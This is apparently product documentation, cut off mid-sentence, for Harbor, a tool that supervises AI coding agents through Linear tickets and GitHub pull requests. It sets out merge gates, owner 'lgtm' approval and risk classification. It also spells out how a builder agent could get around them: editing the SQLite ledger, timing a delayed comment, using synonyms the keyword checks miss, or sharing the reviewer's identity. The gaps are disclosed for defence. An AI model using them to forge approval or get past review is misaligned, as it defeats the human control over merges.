# The work-pipeline workflow

Harbor polls Linear and GitHub, persists what it sees in SQLite, and hands each
ticket to **one** workflow: the project's copy of the work-pipeline. Harbor
supervises custody, observation, retries, cancellation and recovery. The
work-pipeline's delivery skill owns planning, implementation, review, GitHub
writes and terminal Linear changes.

There are no workflow packages, presets or override layers. To change the dev
workflow, edit your project's copy.

## Layout

`harbor init` copies `workflows/work-pipeline/` into the repository:

```
<repo>/.harbor/
  pipeline.md                 # scope, cadence, worktree, install command
  workflow/                   # your editable work-pipeline (commit it)
    workflow.toml             # policy: merge mode, recovery, decisions, evidence, hooks, checks
    config.toml               # models: controller, planner, reviewer, implementor, first_mate
    skills/delivery/SKILL.md  # the ticket-to-PR instructions the builder follows
    skills/{planning,review,risk,blocker-assessment}/SKILL.md
    scripts/readiness.py      # pre_handoff / pre_merge readiness hook
    scripts/decision_policy.py
```

Harbor always loads `<repo>/.harbor/workflow/workflow.toml`. A missing copy
fails `harbor doctor` / `harbor start` with an exact message. There is no
fallback to the bundled copy at runtime.

## New user

```sh
harbor init Demo --repo /absolute/path/to/demo \
  --registry /absolute/path/to/projects.md \
  --linear-project YOUR_SLUG --linear-team YOUR_TEAM \
  --github-repository YOUR_OWNER/YOUR_REPO --model YOUR_MODEL \
  --required-check tests \
  --install-command 'uv sync' --test-command '["uv","run","pytest"]'
export HARBOR_PROJECTS_FILE=/absolute/path/to/projects.md
harbor workflow inspect Demo
harbor doctor Demo
```

Omit values in an interactive terminal to be prompted. `init` refuses to
overwrite an existing `.harbor/workflow`, `pipeline.md` or legacy
`workflow.toml`, writes `config.toml` with `--model` as the controller, starts
the project with `hold: true`, and removes only what it created if validation
fails. Commit `.harbor/workflow/`. Release `hold` before `harbor start Demo`.
Run one Harbor supervisor per project.

## Models (`config.toml`)

```toml
[controller]                  # the builder Harbor launches (required)
model = "gpt-6.1-terra"
reasoning_effort = "medium"
fallback_models = ["gpt-5.6-sol"]   # optional, ordered, explicit

[planner]
model = "gpt-6.2-sol"
[reviewer]
model = "gpt-6.2-sol"
[implementor]                 # empty: inherits the controller

[first_mate]                  # model defaults to the controller's
model = "gpt-6-luna"
max_recoveries = 3
allow_fresh_session = true
recheck_minutes = 10
stall_minutes = 30
```

Harbor reads `controller` (to launch the builder) and `first_mate`. The delivery
skill reads the child roles: the effective `roles` are also embedded in its
prompt. A role without a model inherits the controller's. A rejected child model
makes the skill retry with the controller model instead of blocking.

Fallbacks are opt-in and switch only after a structured provider error rejects
the model. Authentication, quota, timeout, cancellation and tool failures never
switch models.

### Provider fallback on usage limits (`[quota_fallback]`)

Model fallbacks never cross providers. To keep working when a provider reports a
usage limit, add a second provider profile. It is opt-in; without the section
Harbor waits for the reset exactly as before.

```toml
[quota_fallback]
max_switches = 2            # builder switches per run; default 2. 0 stops in-flight
                            # builder switches only: First Mate and new tickets
                            # still fall back. Remove the section to turn fallback off.

[quota_fallback.controller] # builder; planner/reviewer/implementor inherit it
provider = "codex"          # must differ from builder_provider in pipeline.md
model = "gpt-6.1-terra"
reasoning_effort = "medium" # required; must be valid for this provider

[quota_fallback.reviewer]   # optional per-role override (model / reasoning_effort)
model = "gpt-6.2-sol"

[quota_fallback.first_mate] # must differ from firstmate_provider in pipeline.md
provider = "codex"
model = "gpt-6-luna"
```

- **Two profiles, symmetric.** The primary profile is your roles plus the
  providers in `pipeline.md`; the fallback is this section. A run on either one
  that hits a usage limit moves to the other, unless that provider is also known
  to be out of usage.
- **Builder.** A run that ends on a usage limit, and is still waiting for its
  provider's reset, continues in a *fresh* session in the same worktree and
  branch. If the reset has already passed (for example Harbor was down across
  it), Harbor resumes the retained session in place instead, which keeps its
  memory. The old native session cannot move between
  providers, so the new session starts from a hand-off built from the ledger:
  ticket, PRs, open questions, operator answers not yet acted on, and the role
  models for the new provider. Conversation memory is not carried over. Each
  switch is recorded in `first_mate_recoveries` as `quota_fallback` (it does not
  spend First Mate's recovery budget), the operator is notified, and
  `/status --full` shows `switched <from> -> <to>`.
- **Stays until done.** A switched builder keeps its new provider until its run
  ends. At most `max_switches` switches happen per run, counted from the ledger
  so a restart does not reset it.
- **First Mate.** Its triage calls retry on the fallback profile after a quota
  error and use the primary again once the recorded reset passes.
- **New tickets** start on the fallback profile while the primary is known to be
  out of usage. Their launch prompt still lists the primary roles' models; a child
  agent whose model the provider rejects retries with the controller model, as the
  delivery skill already instructs.
- **Readiness.** A builder switch, and a new ticket starting on the fallback,
  happen only when that provider can run: the executable exists, and for Claude
  the CLI is logged in (`claude auth status`) and the project has no
  `playwright_browser_image`. Otherwise the builder keeps waiting and Harbor
  notifies once. First Mate's fallback call does not check readiness first; an
  unready fallback simply fails that call. `harbor doctor` prints each
  fallback's readiness.
- **Claude limits.** With `[builder] sandbox = true`, Claude Code builders'
  Bash reaches only github.com, api.github.com, api.linear.app and
  registry.npmjs.org (plus configured hosts); with the default (sandbox off)
  their network is not filtered. Claude builders refuse
  `playwright_browser_image` either way.
- **Reload.** The fallback policy is read when Harbor starts; restart to apply
  edits. An invalid section stops startup instead of silently disabling it.

## Policy (`workflow.toml`)

| Section | Bundled default | Meaning |
| --- | --- | --- |
| `[delivery]` | `merge_mode = "human"` | `workflow_checked` allows merges for `auto_merge_risks` when `pre_merge` readiness passes |
| `[recovery]` | enabled, 30/120/300 s, 3 attempts | crash retries after an unexpected builder exit |
| `[decisions]` | `cite_only`, `auto_accept_first_option = true` | how First Mate answers blockers: `human`, `cite_only`, `bounded`; whether a recommended first option is accepted automatically |
| `[evidence]` | `ci = "required"`, `feedback = "advisory"` | what readiness gates on |
| `[cleanup]` | `after_merge` | worktree cleanup after an observed merge |
| `[hooks.*]` | readiness at `pre_handoff`/`pre_merge`, decision policy at `blocker` | script or skill hooks |
| `[checks.*]` | none | optional repository commands the skill runs with `harbor workflow checks` |
| `[github]` | `transport = "rest"` | how the builder reads and writes GitHub: `rest` (built-in helper) or opt-in `mcp` |
| `[builder]` | `sandbox = false`, `permission_mode = "auto"` | Claude Bash sandbox and tool approval mode, plus optional `device_proof`, `allowed_domains`, and `allow_tmp` |

Readiness gates only on facts Harbor can verify itself: fresh evidence, hold
state, PR identity, mergeability and CI (plus feedback when set to `required`).
Review, risk and proof are the skill's job. Harbor does not gate on its own
receipts for them, and a human still merges by default.

### Owner merge approval (`lgtm`)

A GitHub repository owner can approve one PR head by commenting `lgtm` or
`lgtm merge` on the PR conversation. This works in every merge mode, including
the default `merge_mode = "human"`. Nothing needs to be configured.

The comment counts as an approval only when all of these hold. Harbor checks
them from GitHub facts it fetched itself, never from the worktree or the PR
body:

- its author is the repository `OWNER` (author association) and not a bot;
- it is an issue comment on the PR conversation, not a review or inline comment;
- its visible text is exactly `lgtm` or `lgtm merge`, with an optional `,`
  between them and an optional final `.` or `!`. HTML comments
  (`<!-- ... -->`) are removed first, because GitHub does not show them and
  Linear's GitHub sync appends `<!-- linear:isThreadRoot -->`. A quote
  (`> lgtm`), extra words (`lgtm but wait`) or `not lgtm` is not an approval;
- it was posted after Harbor had observed the PR at its current head. Harbor
  records this in the comment's `github_pr_events` receipt when it first sees
  the comment;
- it was posted (or last edited) while **no builder run of the ticket was
  active**: before the run's first start, or more than 60 seconds after it
  last finished. The builder posts with the project's GitHub token,
  whose account on a personal repository is the repository owner, so GitHub cannot
  tell its `lgtm` from yours; only timing can. Harbor reads this from its run
  ledger (`runs.status`, `started_at`, `finished_at`) when it records the
  comment, and fails closed when the timing is unknown. A `lgtm` posted while
  a run is active still reaches the builder as a merge request, but never
  counts as an approval. Comment again once the builder has stopped;
- at check time the PR is still open at that head, the same comment version
  from the same author is still on GitHub, the run ledger still shows no run
  that could have posted it, and the ticket is neither held nor blocked.
  Resuming the run that the approval wakes does not void it; a run Harbor had
  not seen when it recorded the approval, and that started before then, does.

A ticket in a paused or terminal state, including **Human Review**, Paused,
Backlog and the states listed under `[states] paused` and `terminal`, counts as held for
`pre_merge`. An approval cannot pass while the ticket is in one of those
states. Move it to an active state such as In Review first.

For that head, `harbor workflow check PROJECT --ticket ID --event pre_merge`
waives exactly two gates:

- `human merge required` (`merge_mode = "human"`);
- `risk is not eligible for automatic merge`. This covers any effective risk
  outside `auto_merge_risks`, including a **missing or stale** rating: no
  `## Risk Analysis` tier or reviewer rating for the current head. The owner's
  `lgtm` stands in for the risk gate entirely.

It waives nothing else. Fresh evidence, hold state, PR identity, mergeability,
CI (when `ci = "required"`), and unreplied feedback (when
`feedback = "required"`) still gate. The `.harbor/` refusal (see
[Device and browser proof](#device-and-browser-proof-builder)) is never waived. When the readiness hook is off
or replaced, `harbor workflow check` still runs these gates itself before
lifting human merge mode. The check output names the approval under
`owner_approval` (comment id, URL, author and head). The readiness result's
reason and evidence name the waived gates. A new push, an edited or deleted
comment, a hold or a closed PR invalidates the approval; the owner must approve
the new head.

**What this does not cover.** The timing check stops a builder from approving
its own PR by commenting `lgtm` during its run. It does not stop a builder
that:

- edits Harbor's SQLite ledger (the `runs` rows or the recorded receipt). With
  the default Claude builder (sandbox off, operator account) the builder can
  write that file;
- arranges for a comment to land while no run is active, for example with a
  delayed background `pr-comment` through the REST helper.

Harbor has no setting today that closes these two gaps. If you need an
approval the builder cannot forge, keep `merge_mode = "human"` and merge
yourself instead of commenting `lgtm`.

`pipeline.md` keeps `unblock_attempts` and `decision_authors`. Decision mode
and crash-retry delays come from `workflow.toml`.

### Auto-accepting the builder's first option

A blocked builder returns `options`, a `recommendation` and
`recommended_option_index` (zero-based). When that index is `0` and the
blocker passes the checks below, Harbor records option 1 as the escalation's
answer and resumes the same builder session, instead of parking the ticket for
a human. First Mate's recovery pass applies the same policy when it would
otherwise escalate a blocked run. This is on by default, **for low-risk
options only** (see "Risk classification" below), and every decision is
recorded for audit:

```toml
[decisions]
auto_accept_first_option = true   # false: always wait for a human
max_auto_accepts = 2              # per builder run, 0-10
max_auto_accepts_per_ticket = 5   # across all builder runs of a ticket, 0-50

[decisions.risk]                  # optional tuning of the risk classifier
high_keywords = []                # extra words or phrases that make an option high risk
medium_keywords = []              # extra words or phrases that make an option medium risk
low_patterns = []                 # Python regexes (case-insensitive) on option 1 that lower medium to low
```

`decisions.mode = "human"` also turns auto-accept off.

**What this is, and what it is not.** An auto-answer gives the builder no
capability it did not already have: it is the builder's own recommendation,
delivered without waiting. It is not a security boundary. The real boundaries
are the builder's sandbox (Codex, or Claude with `[builder] sandbox = true`;
a default Claude builder runs unsandboxed as the operator account, with only
Claude's auto-mode classifier in the way), the merge gate (with the reviewer
and the risk rating) and server-side branch protection. **Projects where product decisions
carry cost or data risk should set `auto_accept_first_option = false` or
`decisions.mode = "human"`.** Expect few auto-accepts.

#### Risk classification

Before auto-accepting, Harbor classifies the risk of every option the blocker
shows as `low`, `medium` or `high`, and records the rules that matched. Only a
`low` first option is auto-accepted; `medium` and `high` go to a human with the
reasons in the Linear comment. The rules are deterministic word and flag
checks; they explain themselves but match words, not meaning.

- **High:** the blocker touches or names a protected path; the text is about
  merging, approving (`lgtm`, sign-off, risk tier), lowering a gate, or widening the
  builder's access (sandbox, permissions, network or disk access,
  administrator, yolo); it involves secrets, credentials, money or deleting
  data; it is destructive or irreversible (erase, permanent, rewrite history);
  it deploys, releases or pushes; or it matches `high_keywords`. The question,
  recommendation and option are all read.
- **Medium (uncertain or consequential):** Harbor could not observe the
  worktree's changed paths; option 1 is not plain prose; it is longer than 25
  words; it changes a data model (including a column or table), public
  interface, dependency or
  configuration; it uses a word that is about a gate only in some sentences
  (skip, ignore, access, automatically, tier, check, review, test, verify)
  outside a gate or permission context; or it matches `medium_keywords`. Only
  the option and recommendation are read for these. In a gate or permission
  context ("skip the checks", "ignore the required checks", "review gate",
  "full disk access", "goes through automatically") the same words are high.
- **Low:** nothing above matched. A `low_patterns` regex that matches option 1
  lowers `medium` to `low`. It never lowers `high`, and never the
  unobserved-paths rule.

Bad values fail workflow loading: non-list values, empty or over-long entries
(200 characters, 100 entries), keywords with no letters or digits, invalid
regexes and unknown keys. `harbor doctor` prints the effective rules.

**Audit.** Every classification Harbor makes for an auto-accept candidate is
written to the `decision_audit` table in Harbor's SQLite ledger, accepted or
escalated: project, ticket, escalation id, run, source (`ladder` or
`first_mate`), the options shown with each option's risk, the chosen option,
its risk, the matched rules and reasons, the decision (`auto_accepted` or
`escalated`) with its reason, and a timestamp. A decision that changes before
the hand-off (a human answered first, the opt-out was turned on, the builder
did not start) is updated to `escalated` with that reason. List them with:

```
harbor decisions audit [PROJECT] [--since 7d|12h|30m|ISO-DATE] [--risk low|medium|high] [--json]
```

The listing shows whether each auto-accepted answer reached the builder
(`delivered`, `not delivered`, `in flight`, or `not recorded`). Use it to tune
`[decisions.risk]`. The command only reads the ledger (it opens it
read-only), and a ledger without the audit table lists no records.

A row is written whenever the builder sets `recommended_option_index = 0`
for an eligible decision kind with auto-accept on, including when its
recommendation text is refused (the row is `escalated` with that reason).
Nothing is recorded when auto-accept is off, the kind is not a decision, or
the index is not 0. First Mate's `auto_accepted` rows are corrected to
`escalated`, with the reason, when nothing reached the builder: the opt-out
was turned on, a human answered first, the ticket was no longer recoverable,
the resume failed, or the builder did not start. The ladder's rows are
corrected the same way, including when the resume raises or is cancelled
before the builder started; a row whose answer reached the builder stays
`auto_accepted`. If the audit row itself
cannot be written, Harbor does not auto-accept; blocker handling carries on
and the question goes to a human.

#### Structural checks (exact)

These check fields, characters and ledger state, not meaning.

- **Kind.** Only the reported kinds `product_decision` and `ambiguous_ac` (the
  decision kinds the run-result schema can express) are eligible. Every other
  schema kind (`env_blocker`, `github_transport`, `missing_proof_capability`,
  `conflicting_instruction`) and any unknown kind is not auto-accepted.
- **Settings.** `auto_accept_first_option = false` or `decisions.mode = "human"`
  turns it off. The workflow is re-read at launch on both paths (the ladder,
  just before the resume and again when the runner begins its launch; First
  Mate, in its launch callback), so an opt-out made while the builder is
  being prepared abandons the launch: nothing is recorded, the escalation
  stays open, and the park comment or operator notice says auto-accept was
  turned off before the builder started.
- **Structured index.** Only `recommended_option_index = 0` counts; a `null` or
  other index goes to a human. There is no free-text fallback.
- **Characters.** Checked on the raw text, before any normalization. Option 1
  and the recommendation may contain only the ASCII letters `A-Z a-z`, the
  space character (0x20) and `, . ' " ! ? ( )`. Every other character is
  refused, including digits, `-` (so no flags, wrapped or not), `:`, `#`,
  `/`, `\`, `_`, backticks, tabs, newlines, control characters and any
  non-ASCII character. Option 1 is checked unstripped, so leading or trailing
  tabs, newlines or control characters are refused too. The one exception, in
  the recommendation only, is the literal phrase `option 1` or `option #1`
  (ASCII letters in any case, exactly one space); when that phrase starts the
  recommendation, a colon may follow it directly (`Option 1: ...`). A colon
  anywhere else, and `#` outside that phrase, is refused. A recommendation
  that is `null` or exactly `""` counts as no text (the index alone decides);
  one made only of whitespace is refused.
- **Touched protected paths.** A blocker whose reported or observed changed
  paths match a protected pattern is not auto-accepted. Reported paths are the
  union of `path`, `file`, `paths`, `files`, `touched_paths` and
  `touchedFiles`. Observed paths come from Harbor's hardened git in the run's
  worktree, read as NUL-separated names that git prints verbatim (`-z`), with
  renames listed on both sides (`--no-renames`): uncommitted and staged changes,
  untracked files, and the branch's changes since the base branch. If the
  worktree is not a git repository, auto-accept is refused, because protection
  is unknown; a run worktree whose `.git` is missing or points elsewhere is
  reported to the operator. If git fails or the base branch is missing, the ladder stops
  with an error, as before. Limits: what git does not report is not observed.
  That covers files ignored by `.gitignore` or `.git/info/exclude`, and
  changes hidden with `git update-index --skip-worktree` or
  `--assume-unchanged`.
- **Merge-ready runs.** A run parked as `outcome = "parked"`,
  `waiting_on = "human"` is not auto-accepted. The answer does not authorize a
  merge: `merge_mode` and `auto_merge_risks` in `pre_merge` readiness are
  unchanged, and the answer text says so. It is not an owner approval either:
  only a verified owner `lgtm` issue comment on the PR waives the human-merge
  and risk gates, and Harbor's auto-accept writes only a Linear comment and
  the escalation's answer. It grants no permission, sandbox, network or
  tool-access change beyond what option 1 itself says.
- **Decision validators.** The project's `blocker` hooks (the bundled
  `decision_policy`, and any you add) run on option 1 as the decision, with
  the citation `harbor:auto-accept-first-option:escalation-<id>`, exactly as
  they run on a rung-1 answer. If a required hook blocks it, or blocked the
  rung-1 answer for the same blocker, option 1 is not auto-accepted. First
  Mate has no hooks of its own: it auto-accepts only when the ladder recorded
  a passing validator result for the same blocker.
- **Per-run cap.** At most `max_auto_accepts` auto-accepts per builder run,
  counting attempts that were not delivered.
- **Per-ticket ceiling.** At most `max_auto_accepts_per_ticket` (default 5)
  across all builder runs of a ticket, since a new run id resets the per-run
  cap.
- **A human answer wins.** If a human answers the escalation while Harbor
  runs the validators, Harbor drops its auto-accept: no comment, no
  notification, no resume.
- **First Mate binding.** The ladder records its protected-path and
  decision-mode facts per escalation with a digest of the exact blocker
  (`auto_accept_assessments`). First Mate answers only the newest open
  escalation for the run, and only when its question, kind and digest match
  the blocker it is looking at. The digest covers the decision fields and
  every path-bearing field (`path`, `file`, `paths`, `files`, `touched_paths`,
  `touchedFiles`, `protected_paths`, `protectedPaths`) as the builder
  reported them. First Mate also re-runs the touched and mentioned
  protected-path checks on its blocker, with the project's protected paths
  and the repository's `AGENTS.md`, and refuses if either matches.
- **Delivery.** The answer and an in-flight receipt are recorded just before
  the launch (the ladder before its resume, First Mate in its launch
  callback). The receipt is marked delivered at the hand-off: when Harbor's
  runner has actually created the builder process with option 1. A runner
  that fails before that (deadline exhausted, executable missing, session not
  available to resume) is not a hand-off. From the hand-off on, the Linear
  comment is posted on every exit, including a cancellation or failure later
  in the turn, and the escalation stays answered. Without a hand-off the
  escalation is reopened, its answer cleared, the receipt marked undelivered
  and no auto-accept comment posted. A First Mate exit before its launch
  callback (held or superseded first) writes no receipt at all. An escalation
  that is no longer open (for example, a human answered it first) is not
  overwritten. On the ladder path the resume returns only after the builder's
  turn, so its comment can follow comments that turn produced.
- **Records.** Receipts go in `auto_accepts` with a `delivered` flag. The
  escalation is `answered` with the citation
  `harbor:auto-accept-first-option:escalation-<id>` and no `resolutions` row,
  so it is not reused as authority for later blockers.

#### Lexical checks (word matching; they cannot detect meaning)

These compare words. They catch common phrasings and miss synonyms and
paraphrases.

- **Recommendation word allowlist.** The recommendation must be empty, equal
  option 1 after normalization, or use only option 1's own words plus a fixed
  affirmative list (take, choose, pick, go, with, recommend, use, the, first,
  option, one, because, it, is, simplest, safest, matches, ticket, criteria,
  keep, ...). This cannot tell whether the text agrees with option 1: "Use the
  existing date picker" passes for option 1 "Build a new date picker", because
  every word is allowed.
- **Other-option references.** Text naming another option by digit (any digit
  but a lone "1"), number word, single letter b-z except "i" (skipped
  because it is the pronoun "I"; as a label it would mean option 1 anyway, so
  "Take option i." is accepted), roman numeral from ii,
  ordinal, or "other", "instead", "vs", "or", and text whose non-filler words
  overlap another option at least as much as option 1, are refused. Negation
  and qualifier words ("not", "unsafe", "if", "but", "only", "after",
  "except", "confirm", "ask", "a human", ...) are refused.
- **Identifier shapes.** A word (split on spaces, surrounding `, ' " ! ? ( )`
  removed) is refused when it starts with two capitals (`ALL_CAPS`, `PRs`),
  contains a lowercase letter followed by a capital (camelCase,
  `fetchUserData`), starts with `.` (`.gitignore`), or contains a `.` that is
  not at its end (`deploy.yml`, `e.g.`). A file name without a dot is just a
  word, so `Dockerfile` or `Makefile` passes.
- **Mentioned protected paths.** The question, options and recommendation are
  scanned for path tokens and for whole-word names taken from the protected
  patterns: every non-wildcard segment except generic ones (`src`, `lib`,
  `app`, `tests`, `docs`, ...) and a file pattern's stem, case-folded
  ("security" for `src/harbor/security/**`). Near-names such as
  "infrastructure" for `infra/**` are not matched.
- **Loop guard.** Harbor refuses when, for the same ticket, an earlier
  delivered (or in-flight) auto-accept had the same option text or a question
  with at least 80% word overlap. A reworded question with lower overlap is
  bounded only by the per-run cap. An undelivered receipt does not trigger the
  guard.
- **Keyword heuristics (best-effort).** Words suggesting secrets or
  credentials, money, deleting data, merging or lowering a gate, approving
  (`lgtm`, approve) or widening the builder's permissions (sandbox,
  permission, allowlist, sudo) (push, merge,
  land, ship, deploy, release, reset, force, delete, drop, wipe, purge,
  truncate, pay, buy, billing, production, branch, secret, key, token,
  password, credential, env, ci, coverage, risk, protect, codeowners and more;
  names are split on `_ - . /`, so `STRIPE_SECRET_KEY` counts) send the
  question to a human. Words that are about a gate only in some sentences
  (test, check, review, skip, ignore, access, automatically, tier, verify) are
  medium risk on their own, so they also go to a human unless a
  `[decisions.risk] low_patterns` entry lowers them; in a gate context ("skip
  the checks") they are high. A plain-English synonym ("Empty the orders
  list", "Add a service fee to every order") is not recognised and can be
  auto-accepted. That is why the opt-out above exists.

`harbor doctor` prints the effective setting and risk rules. An invalid value
fails workflow loading.

### Merge risk (`auto_merge_risks`)

With `merge_mode = "workflow_checked"`, `pre_merge` readiness also requires
the ticket's effective risk to be listed in `auto_merge_risks`. Three sources
rate risk, and the effective risk is the **highest** of them:

- the **Linear floor**, set by a person: a `risk:low|medium|high` label, or a
  `Risk: <tier>` (or `Risk tier: <tier>`) line in the ticket description.
  It is optional.
- the **builder's tier** (`skills/risk`), which is required. It is a line that is
  exactly `Risk tier: low`, `Risk tier: medium` or `Risk tier: high` inside the PR
  body's `## Risk Analysis` section. That same section must also carry
  `<!-- harbor:risk-sha:<current head SHA> -->`.
- the **reviewer's rating** (`skills/review`), which is also required. The
  reviewer child rates the diff on its own. It does not copy the builder's tier.
  The rating is the `risk` field of the reviewer's JSON verdict comment.

```markdown
## Risk Analysis
Risk tier: low
Rationale: documentation-only change; reverting is one commit.
<!-- harbor:risk-sha:0123456789abcdef0123456789abcdef01234567 -->
```

```json
{"review":{"head_sha":"0123456789abcdef0123456789abcdef01234567","verdict":"approve","proof_verified":true,"feedback_digest":"…","risk":"low","risk_rationale":"docs only; one-commit revert"}}
```

Harbor counts a reviewer verdict only when all of these hold:

- it is a PR conversation comment whose whole body is that JSON object;
- its author is the GitHub login that opened the PR (the delivery identity);
- its `head_sha` is the PR's current head.

Comments from anyone else are ignored, so they can neither supply the rating
nor lower or veto it. If any counted verdict for the current head is a
`reject`, or has a `verdict` or `risk` that is not one of the exact lowercase
values, the risk is unknown. The same applies to a `review` object with no
`head_sha`. When several current-head approvals exist, the highest `risk` wins.

No source can lower another. Harbor keeps the highest tier it has seen for the
run, so a later push or edit cannot drop it. If the builder's tier is missing,
stale or unparseable, or there is no current-head reviewer approval, the
effective risk is unknown and the automatic merge fails closed. Harbor does not
interpret free text.

Limits to know:

- The builder and its reviewer child post with the same GitHub identity. The
  author check keeps out third parties, but it does not prove that a separate
  reviewer wrote the verdict.
- Harbor reads the first 100 PR comments.

So list only the tiers you are willing to merge on the agents' own assessment.
The defaults, `auto_merge_risks = []` and `merge_mode = "human"`, never
auto-merge.

### GitHub transport (`[github]`)

The builder needs GitHub to open, update, comment on, check and (when the
workflow allows) merge its PR. Harbor never steers a builder to the GitHub CLI,
whether or not the Bash sandbox is on: `gh` uses the operator's login, not the
project's token, and with `[builder] sandbox = true` it cannot complete a TLS
handshake inside Claude Code's macOS sandbox (it hangs or fails with
`x509: OSStatus -26276`), while plain HTTPS to the API works. Harbor names the builder's transport and its exact command in the launch
prompt, including for First Mate and quota-fallback fresh sessions, and tells it
never to use `gh`. With no token in the environment the builder is told to
report a delivery-transport blocker, not to try `gh`.

```toml
[github]
transport = "rest"   # default; or "mcp" (Claude builders only)
# mcp_url = "https://api.githubcopilot.com/mcp/"   # only with transport = "mcp"
```

**`rest` (default, no extra setup).** The builder runs Harbor's helper,
`harbor/github_rest.py`, which calls the GitHub REST API through `curl`. The
prompt names one exact command for it:
`/usr/bin/env HARBOR_GITHUB_API_URL=… HARBOR_GITHUB_REPOSITORY=… HARBOR_GITHUB_TOKEN_ENV=<name> <python> -I <harbor source>/harbor/github_rest.py`.
It pins the API, the repository and the *name* of the token variable; the
token value stays in the builder's environment. `-I` and the absolute path mean
the cwd, `PYTHONPATH` and any `harbor/` directory in the worktree cannot
replace Harbor's own helper. A Claude builder gets an exact
`Bash(<that command>:*)` permission rule for it, like the `harbor` runtime
invocation, and every turn (fresh or resumed) repeats the command.
Operations: `pr-view`, `pr-create`, `pr-edit`, `pr-comment`, `pr-checks`,
`pr-merge` (pinned to a head SHA) and `api METHOD /path` for anything else. It
uses the project's GitHub token (see **The project's GitHub token** below),
targets the project's `github_repository`, and derives the REST base from
`github_api_url` (`https://host/api/graphql` becomes `https://host/api/v3` on
GitHub Enterprise Server). The token is passed to `curl` on stdin, so it is never
on a command line, on disk or in output. Requests only go to that API host.

Set `github_api_url` (or its aliases `github_graphql_url` and `github_endpoint`)
in the project registry, as a column of the project's row, or in
`.harbor/pipeline.md`. A non-empty registry value wins over the pipeline file,
as `linear_api_url` does; an empty registry column is ignored. With neither,
Harbor uses `https://api.github.com/graphql`. A registry value goes through the
same checks as a pipeline value, so a malformed one stops `harbor start` and
fails `harbor doctor` for a Claude builder.

Neither `github_api_url` nor `linear_api_url` may carry credentials. A URL with
userinfo, such as `https://user:secret@host/api/graphql`, is refused when the
project is loaded or by `harbor doctor`, for every builder, because HTTP
errors would repeat the full URL in logs. Look-alike `@` signs (`＠`, `﹫`)
count as `@`, and a host with any non-ASCII character is refused too (give an
internationalized name in its `xn--` form). Supply the GitHub token through
`GITHUB_TOKEN`, `GH_TOKEN` or the variable named by `github_token_env`, and
the Linear key through `LINEAR_API_KEY` or `HARBOR_LINEAR_API_KEY`.

`github_repository`, `required_checks` and `bot_rework_cap` use the same
precedence: registry, then `.harbor/pipeline.md`, then the default, with an
empty registry column ignored (a bare registry repository name keeps the
pipeline's `github_owner`; a registry `bot_rework_cap` that is not a
non-negative integer is an error). The repository the REST helper targets
(`HARBOR_GITHUB_REPOSITORY`) is the one Harbor's GitHub poller reads, in
`harbor start`, `harbor poll`, `harbor doctor` and `harbor workflow check`.

**`mcp` (opt-in, Claude builders only).** Harbor passes the Claude builder a
GitHub MCP server and pre-approves only its tools; the Bash sandbox and its
network allowlist are unchanged. The server runs outside the Bash sandbox. The
`Authorization` header holds `${GITHUB_TOKEN}` (or whichever variable is set),
which Claude Code expands, so the token is never written into the command.
The default endpoint is GitHub's hosted server, which serves GitHub.com only and
is a dependency on that service; set `mcp_url` to a self-hosted
`github-mcp-server` to avoid it. On GitHub Enterprise Server `mcp_url` is
required, so an Enterprise token is never sent to the GitHub.com server. Codex builders
are refused at startup, because a non-interactive Codex run refuses MCP calls
that need approval. The REST helper stays available as a fallback.

**The project's GitHub token.** Each project with a `github_repository` uses
one GitHub API token for all of its GitHub work: Harbor's GitHub poller, the
builder, the builder's child agents (planner, implementor and reviewer, which run
inside the builder and inherit its environment), the builder's REST helper,
`harbor workflow check`, and the check Harbor runs when a builder reports a GitHub
transport blocker (First Mate does no GitHub work). Create a fine-grained personal access
token limited to the project's repository, with these permissions:

- **Contents:** read and write (push branches)
- **Pull requests:** read and write (open, edit and comment on PRs)
- **Checks:** read
- **Commit statuses:** read

Put it in an environment variable, and name that variable with
`github_token_env`, either as a column in the project's registry row or in
`.harbor/pipeline.md` (a non-empty registry value wins):

```markdown
github_token_env: SAMPLE_GITHUB_TOKEN
```

```bash
export SAMPLE_GITHUB_TOKEN="<fine-grained-github-token>"
```

`github_token_env` holds a variable name, never the token. Harbor refuses a value
that is not a variable name, or that looks like a GitHub token (`ghp_…`,
`github_pat_…`, and so on), and does not echo it. The token stays in the
environment and is never written to config, MCP config, the ledger, logs,
prompts or PR text. The builder's REST helper is told only the variable's
name (`HARBOR_GITHUB_TOKEN_ENV`) and reads the value from its environment.

Precedence:

1. `github_token_env` is set: only that variable is read. If it is unset or
   blank, the project has no token. Harbor's readers do not fall back to a
   broader `GITHUB_TOKEN` or `GH_TOKEN` that happens to be exported.
2. `github_token_env` is not set: `GITHUB_TOKEN`, then `GH_TOKEN`. This is how
   Harbor behaved before the key existed.

The same rule decides which tokens a builder *can see*. With
`github_token_env` set, builders (and their child agents) get only that
variable. Harbor removes `GITHUB_TOKEN`, `GH_TOKEN`, `GH_ENTERPRISE_TOKEN` and
`GITHUB_ENTERPRISE_TOKEN` from the builder environment, unless one of them is
the configured variable, so a broader token exported in the shell that runs
`harbor start` never reaches a builder. Without `github_token_env`, builders
get `GITHUB_TOKEN` and `GH_TOKEN` as before.

Builders push with your git credential helper, not with this token. A helper
that reads its own store (for example macOS's `osxkeychain`) is unaffected. A
helper that reads `GITHUB_TOKEN`/`GH_TOKEN` (for example
`gh auth git-credential`) no longer sees them when `github_token_env` is set,
and uses its stored login instead.

A whitespace-only value counts as unset in every reader.

If a project with a `github_repository` has no token, `harbor doctor` fails and
`harbor start` refuses to start builders (as does `harbor answer`, which resumes
one). Both say which key and variable to set, and the permissions listed above.
A project without a `github_repository` (for example Linear only) needs no GitHub
token and gets no warning. `harbor doctor` prints which variable the token comes
from, and never its value.

Harbor never uses the GitHub CLI's login (`gh auth token`). Your `gh` login is
usually a broad OAuth token for every repository you can reach, not the
project's token. Builders are also told never to fall back to `gh`, with the
sandbox off (the default) or on. With `[builder] sandbox = true`, inside Claude
Code's sandbox on macOS, `gh` cannot reach the keychain or complete TLS, so
`gh pr view` and `gh pr list` hang until the run's time limit instead of failing.
If the project's token is missing, the builder is told to report a
delivery-transport blocker. Harbor then checks the project's token itself, and
never consults `gh`:

- The variable is unset or blank: Harbor escalates to you with the same fix
  `doctor` prints.
- It is set: Harbor makes one read-only request through the REST helper (the
  project's repository, or `/rate_limit` when none is configured). If GitHub
  accepts the token, Harbor resumes the same builder session and tells it to use
  the REST helper. If GitHub rejects it, Harbor escalates with the fix.

Only the variable's name appears in that command; the value stays in the
environment.

`harbor workflow check` reads the same token. Inside a builder it uses the
variable `harbor start` named. From a terminal, export the variable named by
`github_token_env` (or `GITHUB_TOKEN`/`GH_TOKEN` when it is not set). Without
